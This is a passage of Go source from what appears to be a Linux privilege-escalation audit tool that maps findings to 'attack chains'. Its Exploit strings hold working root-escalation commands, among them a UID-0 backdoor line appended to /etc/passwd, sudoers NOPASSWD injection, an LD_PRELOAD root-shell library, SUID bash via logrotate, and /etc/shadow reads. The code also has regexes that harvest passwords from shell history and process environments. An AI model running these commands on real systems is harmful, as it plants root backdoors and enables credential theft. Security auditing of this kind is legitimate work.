	cmdNormalized := command
	for _, op := range []string{"&&", "||", ";", "|"} {
		cmdNormalized = strings.ReplaceAll(cmdNormalized, op, "\n")
	}
	parts := strings.Split(cmdNormalized, "\n")

	var currentDir string
	for _, part := range parts {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}

		if strings.HasPrefix(part, "cd ") {
			currentDir = strings.TrimSpace(strings.TrimPrefix(part, "cd "))
			currentDir = strings.Trim(currentDir, "\"'")
			continue
		}

		cmdFields := strings.Fields(part)
		if len(cmdFields) == 0 {
			continue
		}

		// Skip variable assignments e.g. VAR=val
		idx := 0
		for idx < len(cmdFields) && strings.Contains(cmdFields[idx], "=") && !strings.HasPrefix(cmdFields[idx], "-") {
			idx++
		}

		// Strip wrappers: sudo, env, nice, nohup
		for idx < len(cmdFields) {
			base := filepath.Base(cmdFields[idx])
			if base == "sudo" {
				idx++
				for idx < len(cmdFields) && strings.HasPrefix(cmdFields[idx], "-") {
					if cmdFields[idx] == "-u" || cmdFields[idx] == "-g" {
						idx += 2
					} else {
						idx++
					}
				}
				continue
			}
			if base == "env" || base == "nohup" || base == "nice" {
				idx++
				for idx < len(cmdFields) && strings.HasPrefix(cmdFields[idx], "-") {
					idx++
				}
				continue
			}
			break
		}
		if idx >= len(cmdFields) {
			continue
		}

		execName := cmdFields[idx]
		baseExec := filepath.Base(execName)
		interpreters := map[string]bool{"bash": true, "sh": true, "dash": true, "zsh": true, "python": true, "python2": true, "python3": true, "perl": true, "ruby": true, "php": true, "node": true}
		if interpreters[baseExec] && idx+1 < len(cmdFields) {
			for a := idx + 1; a < len(cmdFields); a++ {
				arg := cmdFields[a]
				if !strings.HasPrefix(arg, "-") {
					execName = arg
					break
				}
			}
		}

		if execName != "" {
			execName = strings.Trim(execName, "\"'")
			execName = strings.TrimPrefix(execName, "./")

			var resolvedPath string
			if filepath.IsAbs(execName) {
				resolvedPath = filepath.Clean(execName)
			} else if currentDir != "" {
				resolvedPath = filepath.Clean(filepath.Join(currentDir, execName))
			} else {
				resolvedPath = execName
			}

			if resolvedPath == cleanTarget {
				return true
			}
			if absResolved, err := filepath.Abs(resolvedPath); err == nil && absResolved == cleanTarget {
				return true
			}
		}
	}
	return false
}

// checkDefenseMechanisms statically checks if an AppArmor profile exists for the given path
func checkDefenseMechanisms(targetPath string) bool {
	if targetPath == "" {
		return false
	}

	basePath := strings.TrimPrefix(targetPath, "/")
	profileName := strings.ReplaceAll(basePath, "/", ".")

	apparmorProfile := fmt.Sprintf("/etc/apparmor.d/%s", profileName)
	if _, err := os.Stat(apparmorProfile); err == nil {
		return true
	}

	// Check kernel-loaded profiles in /sys/kernel/security/apparmor/profiles
	if data, err := os.ReadFile("/sys/kernel/security/apparmor/profiles"); err == nil {
		content := string(data)
		if strings.Contains(content, targetPath) || strings.Contains(content, profileName) {
			return true
		}
	}

	return false
}

// ── CHAIN 12: Critical File Permissions ──────────────
type CriticalFilePermissionsChain struct{}

func (c *CriticalFilePermissionsChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, fp := range report.FilePermissions {
		if !fp.IsDangerous {
			continue
		}
		if fp.Path == "/etc/passwd" && (fp.IsWorldWritable || fp.IsGroupWritable) {
			results = append(results, ChainResult{
				Name:        "Critical system file /etc/passwd is writable",
				RiskLevel:   "100% CONFIRMED",
				Description: "Add a new user with root UID 0 directly into /etc/passwd.",
				Exploit:     "echo 'backdoor::0:0:root:/root:/bin/bash' >> /etc/passwd && su backdoor",
				TargetPath:  fp.Path,
			})
		} else if fp.Path == "/etc/shadow" {
			if fp.IsWorldWritable || fp.IsGroupWritable {
				results = append(results, ChainResult{
					Name:        "Critical system file /etc/shadow is writable",
					RiskLevel:   "100% CONFIRMED",
					Description: "Change the root password hash directly inside /etc/shadow.",
					Exploit:     "Replace root hash with a known hash → su root",
					TargetPath:  fp.Path,
				})
			} else if fp.IsWorldReadable || fp.Permissions == "readable" {
				results = append(results, ChainResult{
					Name:        "Critical sensitive file /etc/shadow is readable",
					RiskLevel:   "100% CONFIRMED",
					Description: "Read root and other system user hashes offline to crack them.",
					Exploit:     "cat /etc/shadow | grep root",
					TargetPath:  fp.Path,
				})
			}
		} else if fp.Path == "/etc/sudoers" && (fp.IsWorldWritable || fp.IsGroupWritable) {
			results = append(results, ChainResult{
				Name:        "Critical system file /etc/sudoers is writable",
				RiskLevel:   "100% CONFIRMED",
				Description: "Insert NOPASSWD privileges for current user into sudoers config.",
				Exploit:     fmt.Sprintf("echo '%s ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers && sudo -i", report.TargetUser),
				TargetPath:  fp.Path,
			})
		} else if strings.HasPrefix(fp.Path, "/etc/sudoers.d/") && (fp.IsWorldWritable || fp.IsGroupWritable) {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Sudoers drop-in file '%s' is writable", fp.Path),
				RiskLevel:   "100% CONFIRMED",
				Description: "Insert NOPASSWD privileges for current user into the drop-in file.",
				Exploit:     fmt.Sprintf("echo '%s ALL=(ALL) NOPASSWD: ALL' >> %s && sudo -i", report.TargetUser, fp.Path),
				TargetPath:  fp.Path,
			})
		}
	}
	return results
}

// ── CHAIN 13: Dangerous Capabilities ──────────────
type DangerousCapabilitiesChain struct{}

func (c *DangerousCapabilitiesChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, capResult := range report.Capabilities {
		if !capResult.IsDangerous {
			continue
		}
		capsLower := strings.ToLower(capResult.Capabilities)
		if strings.Contains(capsLower, "cap_setuid") {
			exploit := capResult.ExploitHint
			if exploit == "" {
				exploit = fmt.Sprintf("%s (invoke setuid(0) shell or sub-process)", capResult.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Binary '%s' possesses CAP_SETUID capability: %s", capResult.Path, capResult.Capabilities),
				RiskLevel:   "100% CONFIRMED",
				Description: "Binary can manipulate its process UID to 0 (root). If the binary provides execution parameters or a shell spawn, root privilege is achieved.",
				Exploit:     exploit,
				TargetPath:  capResult.Path,
			})
		} else if strings.Contains(capsLower, "cap_sys_admin") {
			exploit := capResult.ExploitHint
			if exploit == "" {
				exploit = fmt.Sprintf("%s -> mount -o rw /dev/sdX /mnt or abuse cgroups release_agent / debugfs", capResult.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Binary '%s' possesses CAP_SYS_ADMIN capability: %s", capResult.Path, capResult.Capabilities),
				RiskLevel:   "100% CONFIRMED",
				Description: "CAP_SYS_ADMIN provides broad kernel administrative capabilities (raw disk mounts, namespace operations, debugfs). Abuse binary execution to mount root filesystems or escape containment.",
				Exploit:     exploit,
				TargetPath:  capResult.Path,
			})
		} else if strings.Contains(capsLower, "cap_dac_override") {
			exploit := capResult.ExploitHint
			if exploit == "" {
				exploit = fmt.Sprintf("echo 'root2::0:0::/root:/bin/bash' >> /etc/passwd via %s", capResult.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Binary '%s' possesses CAP_DAC_OVERRIDE capability: %s", capResult.Path, capResult.Capabilities),
				RiskLevel:   "100% CONFIRMED",
				Description: "CAP_DAC_OVERRIDE bypasses all filesystem permission checks. The binary can read and overwrite /etc/passwd or /etc/shadow to grant immediate root access.",
				Exploit:     exploit,
				TargetPath:  capResult.Path,
			})
		} else if strings.Contains(capsLower, "cap_dac_read_search") {
			exploit := capResult.ExploitHint
			if exploit == "" {
				exploit = fmt.Sprintf("%s /etc/shadow", capResult.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Binary '%s' possesses CAP_DAC_READ_SEARCH capability: %s", capResult.Path, capResult.Capabilities),
				RiskLevel:   "100% CONFIRMED",
				Description: "Abuse capability to bypass directory search and file read checks (e.g. read /etc/shadow or root SSH private keys).",
				Exploit:     exploit,
				TargetPath:  capResult.Path,
			})
		} else {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Binary '%s' possesses dangerous capability: %s", capResult.Path, capResult.Capabilities),
				RiskLevel:   "100% CONFIRMED",
				Description: "Abuse capability on binary to escalate privileges.",
				Exploit:     capResult.ExploitHint,
				TargetPath:  capResult.Path,
			})
		}
	}
	return results
}

// ── CHAIN 14: NFS Exports no_root_squash ──────────────
type NfsNoRootSquashChain struct{}

func (c *NfsNoRootSquashChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, nfs := range report.NFSExports {
		if nfs.IsDangerous && nfs.HasNoRootSquash {
			desc := "Mount the share from a remote client as root, upload a SUID root shell (e.g. /bin/bash with chmod u+s), and execute it locally."
			if nfs.IsWritable {
				desc += " The NFS export directory is also directly writable by the current local user."
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("NFS Export '%s' has no_root_squash", nfs.Path),
				RiskLevel:   "100% CONFIRMED",
				Description: desc,
				Exploit:     fmt.Sprintf("Mount %s remotely -> cp /bin/bash ./shell && chmod +s ./shell -> run locally", nfs.Path),
				TargetPath:  nfs.Path,
			})
		}
	}
	return results
}

// ── CHAIN 15: Dangerous Polkit Rules ──────────────
type PolkitDangerousRulesChain struct{}

func (c *PolkitDangerousRulesChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, pk := range report.PolkitRules {
		if !pk.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Polkit JS rule in '%s' grants passwordless authorization", pk.FilePath),
			RiskLevel:   "100% CONFIRMED",
			Description: fmt.Sprintf("Allows any user or vulnerable group to run action '%s' without credentials.", pk.Action),
			Exploit:     fmt.Sprintf("Trigger the action via pkexec or dbus interface: %s", pk.Action),
			TargetPath:  pk.FilePath,
		})
	}
	return results
}

// ── CHAIN 16: SUID + Writable Library Path (E4) ──────────────
type SuidWritableLibChain struct{}

func (c *SuidWritableLibChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, suid := range report.SUID {
		if len(suid.WritableLibraryPaths) == 0 {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("SUID '%s' has writable library path → .so hijack", filepath.Base(suid.Path)),
			RiskLevel:   "100% CONFIRMED",
			Description: fmt.Sprintf("SUID binary %s loads libraries from writable path(s): %s", suid.Path, strings.Join(suid.WritableLibraryPaths, ", ")),
			Exploit:     fmt.Sprintf("gcc -shared -fPIC -o %s/evil.so evil.c && %s  # .so is loaded with root privileges", suid.WritableLibraryPaths[0], suid.Path),
			TargetPath:  suid.Path,
		})
	}
	return results
}

// ── CHAIN 17: Logrotate → Root Execution (E1) ──────────────────────────────
// Cross-references writable logrotate configs (from A3 scanner) to confirm
// a root code-execution chain.
//
// Two distinct sub-cases:
//  1. The logrotate config file itself is writable — attacker can inject any
//     postrotate command that runs as root the next time logrotate runs.
//  2. The config is not writable but references a postrotate script that IS
//     writable — attacker modifies the script, same outcome.
type LogrotateRootChain struct{}

func (c *LogrotateRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, lr := range report.Logrotate {
		if lr.IsWritable {
			// Case 1: the config itself is writable
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Writable logrotate config '%s' → root code execution", lr.ConfigPath),
				RiskLevel:   "100% CONFIRMED",
				Description: fmt.Sprintf("Logrotate config %s is writable. Injecting a postrotate block causes arbitrary commands to execute as root on the next log rotation (typically daily via cron/systemd timer).", lr.ConfigPath),
				Exploit: fmt.Sprintf(
					"echo -e 'postrotate\n\tcp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash\nendscript' >> %s  # wait for logrotate to run → /tmp/rootbash -p",
					lr.ConfigPath,
				),
				TargetPath: lr.ConfigPath,
			})
		} else {
			// Case 2: a referenced postrotate script is writable
			for _, script := range lr.PostrotatePaths {
				results = append(results, ChainResult{
					Name:        fmt.Sprintf("Writable postrotate script '%s' → root code execution", script),
					RiskLevel:   "100% CONFIRMED",
					Description: fmt.Sprintf("Logrotate config '%s' calls postrotate script '%s' which is writable. Modifying the script causes it to execute as root during the next log rotation.", lr.ConfigPath, script),
					Exploit:     fmt.Sprintf("echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> %s  # wait for logrotate → /tmp/rootbash -p", script),
					TargetPath:  script,
				})
			}
		}
	}
	return results
}

// ── CHAIN 18: Systemd EnvironmentFile → Root Code Execution (E2) ──────────────
// Cross-references writable EnvironmentFile findings (from A6 scanner) to
// confirm a root code-execution chain via service restart.
//
// Attack path:
//  1. Attacker writes LD_PRELOAD=/tmp/evil.so (or PATH=/tmp:$PATH) into the
//     writable env file referenced by a root-owned systemd service.
//  2. Attacker triggers a service restart (if they have restart rights) OR
//     waits for a reboot / scheduled restart.
//  3. systemd exports the env vars into the service process which runs as root
//     → the injected .so / binary executes with root privileges.
type EnvFileRootChain struct{}

func (c *EnvFileRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, ef := range report.EnvFileResults {
		if !ef.IsWritable {
			continue
		}

		var exploit string
		switch ef.InjectionType {
		case "LD_PRELOAD":
			exploit = fmt.Sprintf(
				"# Compile a malicious shared library:\n"+
					"  echo 'void __attribute__((constructor)) init(){setuid(0);setgid(0);system(\"/bin/bash\");}' > /tmp/evil.c\n"+
					"  gcc -shared -fPIC -o /tmp/evil.so /tmp/evil.c\n"+
					"# Inject into env file and trigger restart:\n"+
					"  echo 'LD_PRELOAD=/tmp/evil.so' >> %s\n"+
					"  systemctl restart %s  # or wait for reboot",
				ef.EnvFilePath, ef.ServiceName,
			)
		case "PATH":
			exploit = fmt.Sprintf(
				"# Place a malicious binary shadowing a command the service calls:\n"+
					"  cp /bin/bash /tmp/evil && chmod +s /tmp/evil\n"+
					"# Prepend /tmp to PATH in the env file and trigger restart:\n"+
					"  sed -i 's|^PATH=|PATH=/tmp:|' %s\n"+
					"  systemctl restart %s  # or wait for reboot",
				ef.EnvFilePath, ef.ServiceName,
			)
		default:
			exploit = fmt.Sprintf(
				"# Inject LD_PRELOAD into the writable env file:\n"+
					"  echo 'LD_PRELOAD=/tmp/evil.so' >> %s\n"+
					"# Build evil.so: gcc -shared -fPIC -o /tmp/evil.so evil.c\n"+
					"  systemctl restart %s  # or wait for service restart / reboot",
				ef.EnvFilePath, ef.ServiceName,
			)
		}

		riskLevel := "100% CONFIRMED"
		if ef.RiskLevel == "HIGH" {
			// /etc/default/* may be intentionally writable — downgrade to
			// POTENTIAL so the chain is visible but not over-confident.
			riskLevel = "POTENTIAL"
		}

		results = append(results, ChainResult{
			Name: fmt.Sprintf(
				"Writable EnvironmentFile '%s' (service: %s) → %s injection → root on restart",
				ef.EnvFilePath, ef.ServiceName, ef.InjectionType,
			),
			RiskLevel: riskLevel,
			Description: fmt.Sprintf(
				"Service '%s' (unit: %s) loads environment from '%s' which is writable by the "+
					"current user. Injecting LD_PRELOAD or PATH causes arbitrary code to execute "+
					"as root the next time the service is restarted.",
				ef.ServiceName, ef.ServiceFile, ef.EnvFilePath,
			),
			Exploit:    exploit,
			TargetPath: ef.EnvFilePath,
		})
	}
	return results
}

// ── CHAIN 19: PAM Policy / Script / Module Hijack → Root Code Execution ──────
type PAMRootChain struct{}

func (c *PAMRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, pam := range report.PAMResults {
		if !pam.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("PAM Vulnerability in '%s' (%s) → authentication bypass / root", pam.Path, pam.Type),
			RiskLevel:   pam.RiskLevel,
			Description: pam.Reason,
			Exploit:     pam.ExploitHint,
			TargetPath:  pam.Path,
		})
	}
	return results
}

// ── CHAIN 20: X11 Session Hijack → Desktop Takeover ───────────────────────
type XAuthoritySessionChain struct{}

func (c *XAuthoritySessionChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, x := range report.XAuthority {
		if !x.IsDangerous {
			continue
		}
		targetUser := x.TargetUser
		riskLevel := "LATERAL MOVEMENT CONFIRMED"
		if strings.Contains(targetUser, "root") || targetUser == "0" {
			riskLevel = "100% CONFIRMED"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("X11 Session Cookie readable for user '%s' (%s)", targetUser, x.Path),
			RiskLevel:   riskLevel,
			Description: fmt.Sprintf("Import .Xauthority cookie to capture keystrokes, take screenshots, or inject input into active X11 desktop session of %s.", targetUser),
			Exploit:     fmt.Sprintf("XAUTHORITY=%s xdotool key Super || xwd -root -out /tmp/screen.xwd", x.Path),
			TargetPath:  x.Path,
		})
	}
	return results
}

// ── CHAIN 21: High Reliability Kernel / Software CVE LPE ──────────────────
type VulnerabilitiesKernelChain struct{}

func (c *VulnerabilitiesKernelChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, vInfo := range report.Vulnerabilities {
		if !vInfo.IsDangerous {
			continue
		}
		// In Audit mode, speculative kernel version heuristics are advisory and do not form actionable attack chains
		if vInfo.Software == "Kernel" && report.AuditMode {
			continue
		}
		for _, vul := range vInfo.Vulnerabilities {
			if vul.IsCritical {
				riskLevel := "100% CONFIRMED"
				if vul.PatchStatus == "likely_patched" {
					riskLevel = "POTENTIAL"
				}
				desc := fmt.Sprintf("%s. Kernel/Software version: %s.", vul.Description, vInfo.Version)
				if vul.ContainerNote != "" {
					desc += fmt.Sprintf(" [%s]", vul.ContainerNote)
				}
				results = append(results, ChainResult{
					Name:        fmt.Sprintf("High-Reliability LPE Vulnerability: %s (%s)", vul.CVE, vul.Name),
					RiskLevel:   riskLevel,
					Description: desc,
					Exploit:     vul.ExploitHint,
				})
			}
		}
	}
	return results
}

// ── CHAIN 22: Unauthenticated Local Service Access ────────────────────────
type ServiceBlankAuthChain struct{}

func (c *ServiceBlankAuthChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, s := range report.Services {
		if !s.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Unauthenticated Service '%s' exposed on loopback", s.ServiceName),
			RiskLevel:   "100% CONFIRMED",
			Description: s.Reason,
			Exploit:     s.ExploitHint,
		})
	}
	return results
}

// ── CHAIN 23: D-Bus System Policy Bypass ──────────────────────────────────
type DBusPolicyRootChain struct{}

func (c *DBusPolicyRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, d := range report.DBusPolicy {
		if !d.IsDangerous {
			continue
		}
		exploit := d.ExploitHint
		if exploit == "" {
			exploit = fmt.Sprintf("dbus-send --system --dest=%s / --print-reply org.freedesktop.DBus.Introspectable.Introspect", d.ServiceName)
		}
		riskLabel := "LIKELY"
		if d.RiskLevel == "CRITICAL" {
			riskLabel = "100% CONFIRMED"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("D-Bus Policy Exposure — '%s'", d.ServiceName),
			RiskLevel:   riskLabel,
			Description: d.Reason,
			Exploit:     exploit,
		})
	}
	return results
}

// ── CHAIN 24: SUID/SGID Relative PATH Binary Execution ───────────────────
type FilePermExploitChain struct{}

func (c *FilePermExploitChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, f := range report.FilePermsExploit {
		if !f.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Privileged Binary '%s' uses relative calls → %s", f.Path, f.ExploitMethod),
			RiskLevel:   "100% CONFIRMED",
			Description: fmt.Sprintf("Vector: %s. Unprivileged user can manipulate PATH or working directory to execute arbitrary code.", f.PotentialAttackVector),
			Exploit:     fmt.Sprintf("Prepend payload directory to PATH and execute %s", f.Path),
			TargetPath:  f.Path,
		})
	}
	return results
}

// ── CHAIN 25: Kernel Sysctl Hardening Gap ────────────────────────────────
// ── CHAIN 25: Systemd Drop-in Override → Root Execution ──────────────────
type SystemdOverrideChain struct{}

func (c *SystemdOverrideChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, ov := range report.SystemdOverrides {
		if !ov.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Systemd override vulnerability in '%s' (service: %s)", ov.Path, ov.ServiceName),
			RiskLevel:   ov.RiskLevel,
			Description: fmt.Sprintf("%s. Allows persistence or privilege escalation to root on service restart / boot.", ov.Reason),
			Exploit:     ov.ExploitHint,
			TargetPath:  ov.Path,
		})
	}
	return results
}

// ── CHAIN 26: SUID Dynamic ELF RPATH / RUNPATH Hijacking ──────────────────
type ELFRPathChain struct{}

func (c *ELFRPathChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, r := range report.ELFRPathResults {
		if !r.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("SUID binary '%s' has dangerous %s '%s'", filepath.Base(r.Path), r.TagType, r.Value),
			RiskLevel:   r.RiskLevel,
			Description: r.Reason,
			Exploit:     r.ExploitHint,
			TargetPath:  r.Path,
		})
	}
	return results
}

// ── CHAIN 27: Udev Event Rule & Execution Target → Root ───────────────────
type UdevRootChain struct{}

func (c *UdevRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, u := range report.UdevResults {
		if !u.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Udev rule vulnerability in '%s' (%s)", u.RuleFile, u.Directive),
			RiskLevel:   u.RiskLevel,
			Description: fmt.Sprintf("%s. Allows stealthy root code execution on kernel device events.", u.Reason),
			Exploit:     u.ExploitHint,
			TargetPath:  u.Path,
		})
	}
	return results
}

// ── CHAIN 28: Cron / Task Directory Permission Drift → Root Execution ────
type CronDirRootChain struct{}

func (c *CronDirRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, cd := range report.CronDirResults {
		if !cd.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Cron directory permission drift in '%s'", cd.Path),
			RiskLevel:   cd.RiskLevel,
			Description: fmt.Sprintf("%s. Allows creation of arbitrary crontabs or systemd units executed by root.", cd.Reason),
			Exploit:     cd.ExploitHint,
			TargetPath:  cd.Path,
		})
	}
	return results
}

// ── CHAIN 29: Exposed Process Environment Tokens / Secrets ───────────────
type ProcEnvTokenChain struct{}

func (c *ProcEnvTokenChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, pe := range report.ProcEnvResults {
		if !pe.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Exposed environment secret in process '%s' (PID %d)", pe.ProcessName, pe.PID),
			RiskLevel:   pe.RiskLevel,
			Description: pe.Reason,
			Exploit:     pe.ExploitHint,
		})
	}
	return results
}

// ── CHAIN 30: Package Manager Hook & Repo Hijack → Root ──────────────────
type PackageHookChain struct{}

func (c *PackageHookChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult

	// Check if automated package update timers or crons are running
	hasAutomatedUpdates := false
	var updateTrigger string

	for _, timer := range report.SystemdTimers {
		tLower := strings.ToLower(timer.Path)
		if strings.Contains(tLower, "apt-daily") || strings.Contains(tLower, "unattended-upgrades") ||
			strings.Contains(tLower, "dnf-makecache") || strings.Contains(tLower, "yum-cron") {
			hasAutomatedUpdates = true
			updateTrigger = fmt.Sprintf("Systemd timer/service '%s'", filepath.Base(timer.Path))
			break
		}
	}

	if !hasAutomatedUpdates {
		for _, cron := range report.CronJobs {
			cLower := strings.ToLower(cron.Command)
			if strings.Contains(cLower, "apt") || strings.Contains(cLower, "yum") || strings.Contains(cLower, "dnf") ||
				strings.Contains(cLower, "unattended-upgrade") {
				hasAutomatedUpdates = true
				updateTrigger = fmt.Sprintf("Cron job '%s'", cron.Command)
				break
			}
		}
	}

	for _, pkg := range report.Packages {
		if !pkg.IsDangerous {
			continue
		}

		riskLevel := "POTENTIAL"
		if pkg.IsHookDir && hasAutomatedUpdates {
			riskLevel = "100% CONFIRMED"
		} else if pkg.RiskLevel != "" {
			riskLevel = pkg.RiskLevel
		}

		desc := pkg.Reason
		if pkg.IsHookDir && hasAutomatedUpdates {
			desc = fmt.Sprintf("%s Automated execution is ACTIVE via %s.", pkg.Reason, updateTrigger)
		}

		targetPath := pkg.Path
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Package manager '%s' misconfiguration in '%s'", pkg.Name, pkg.Path),
			RiskLevel:   riskLevel,
			Description: desc,
			Exploit:     pkg.ExploitHint,
			TargetPath:  targetPath,
		})
	}

	return results
}

// ── CHAIN 31: Dynamic Linker & NSS Library Path Injection ────────────────
type LDNSSChain struct{}

func (c *LDNSSChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, r := range report.LDNSSResults {
		if !r.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Dynamic Linker / NSS vulnerability in '%s'", r.Path),
			RiskLevel:   r.RiskLevel,
			Description: r.Reason,
			Exploit:     r.ExploitHint,
			TargetPath:  r.Path,
		})
	}
	return results
}

// ── CHAIN 32: Modprobe Kernel Module Hook & Target Hijack ────────────────
type ModprobeChain struct{}

func (c *ModprobeChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, m := range report.ModprobeResults {
		if !m.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Modprobe configuration vulnerability in '%s'", m.Path),
			RiskLevel:   m.RiskLevel,
			Description: m.Reason,
			Exploit:     m.ExploitHint,
			TargetPath:  m.Path,
		})
	}
	return results
}

// ── CHAIN 33: Exposed Cloud IMDS & Kubernetes Token Harvester ────────────
type CloudMetaChain struct{}

func (c *CloudMetaChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, cm := range report.CloudMetaResults {
		if !cm.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Exposed %s credential token / metadata endpoint", cm.Provider),
			RiskLevel:   cm.RiskLevel,
			Description: cm.Reason,
			Exploit:     cm.ExploitHint,
			TargetPath:  cm.Path,
		})
	}
	return results
}

// ── CHAIN 34: Python VirtualEnv & Script Wrapper Injection ───────────────
type VenvWrapChain struct{}

func (c *VenvWrapChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, vw := range report.VenvWrapResults {
		if !vw.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Writable %s '%s'", vw.TargetType, filepath.Base(vw.Path)),
			RiskLevel:   vw.RiskLevel,
			Description: vw.Reason,
			Exploit:     vw.ExploitHint,
			TargetPath:  vw.Path,
		})
	}
	return results
}

// ── CHAIN 35: Local Account Password Reuse (E3) ───────────────
type PasswordReuseChain struct{}

var (
	reAssignPwd  = regexp.MustCompile(`(?i)(?:password|pass|secret|token|key|pwd)\s*(?:=|:)\s*['"]?([^'"\s&|;<>]+)['"]?`)
	reCliFlagPwd = regexp.MustCompile(`(?i)(?:-p|--password|--pass)\s*['"]?([^'"\s&|;<>]+)['"]?`)
)

func (c *PasswordReuseChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult

	targetUsers := map[string]bool{"root": true}
	if report.TargetUser != "" {
		targetUsers[report.TargetUser] = true
	}
	for _, u := range scanners.CachedSystemUsers() {
		if u.Username != "" && u.Username != "nobody" {
			targetUsers[u.Username] = true
		}
	}

	type candidateCred struct {
		Source, User, Password string
	}
	var candidates []candidateCred

	// 1. From SecretContent snippets
	for _, sc := range report.SecretContent {
		snippetLower := strings.ToLower(sc.Snippet)
		if strings.Contains(snippetLower, "pass") || strings.Contains(snippetLower, "secret") || strings.Contains(snippetLower, "pwd") {
			parts := strings.SplitN(sc.Snippet, ":", 2)
			if len(parts) == 2 {
				val := strings.TrimSpace(parts[1])
				if len(val) >= 4 && len(val) <= 64 && !strings.Contains(val, " ") {
					candidates = append(candidates, candidateCred{
						Source:   sc.Path,
						User:     "",
						Password: val,
					})
				}
			}
		}
	}

	// 2. From HistorySecrets
	for _, hs := range report.HistorySecrets {
		cmd := hs.Command
		if matches := reAssignPwd.FindStringSubmatch(cmd); len(matches) > 1 {
			pwd := strings.TrimSpace(matches[1])
			if len(pwd) >= 4 && len(pwd) <= 64 {
				candidates = append(candidates, candidateCred{
					Source:   hs.HistoryFile,
					User:     hs.User,
					Password: pwd,
				})
			}
		}
		if flagMatches := reCliFlagPwd.FindStringSubmatch(cmd); len(flagMatches) > 1 {
			pwd := strings.TrimSpace(flagMatches[1])
			if len(pwd) >= 4 && len(pwd) <= 64 {
				candidates = append(candidates, candidateCred{
					Source:   hs.HistoryFile,
					User:     hs.User,
					Password: pwd,
				})
			}
		}
	}

	// 3. From ProcEnvResults
	for _, pe := range report.ProcEnvResults {
		if pe.IsDangerous {
			keyUpper := strings.ToUpper(pe.Key)
			if strings.Contains(keyUpper, "PASS") || strings.Contains(keyUpper, "SECRET") || strings.Contains(keyUpper, "PWD") {
				val := strings.TrimSpace(pe.ValueSample)
				if len(val) >= 4 && len(val) <= 64 {
					candidates = append(candidates, candidateCred{
						Source:   fmt.Sprintf("/proc/%d/environ (%s)", pe.PID, pe.ProcessName),
						User:     "",
						Password: val,
					})
				}
			}
		}
	}

	userList := make([]string, 0, len(targetUsers))
	for u := range targetUsers {
		userList = append(userList, u)
	}
	sort.Strings(userList)
	// Cross-reference candidate passwords against system users
	seen := make(map[string]bool)
	for _, cand := range candidates {
		for _, targetUser := range userList {
			if targetUser == cand.User {
				continue
			}

			key := targetUser + "|" + cand.Password
			if seen[key] {
				continue
			}
			seen[key] = true

			// E3 constraint: Report as POTENTIAL only, never active PAM calls
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Potential Credential Reuse: %s credential found in %s", targetUser, cand.Source),
				RiskLevel:   "POTENTIAL - PASSWORD REUSE",
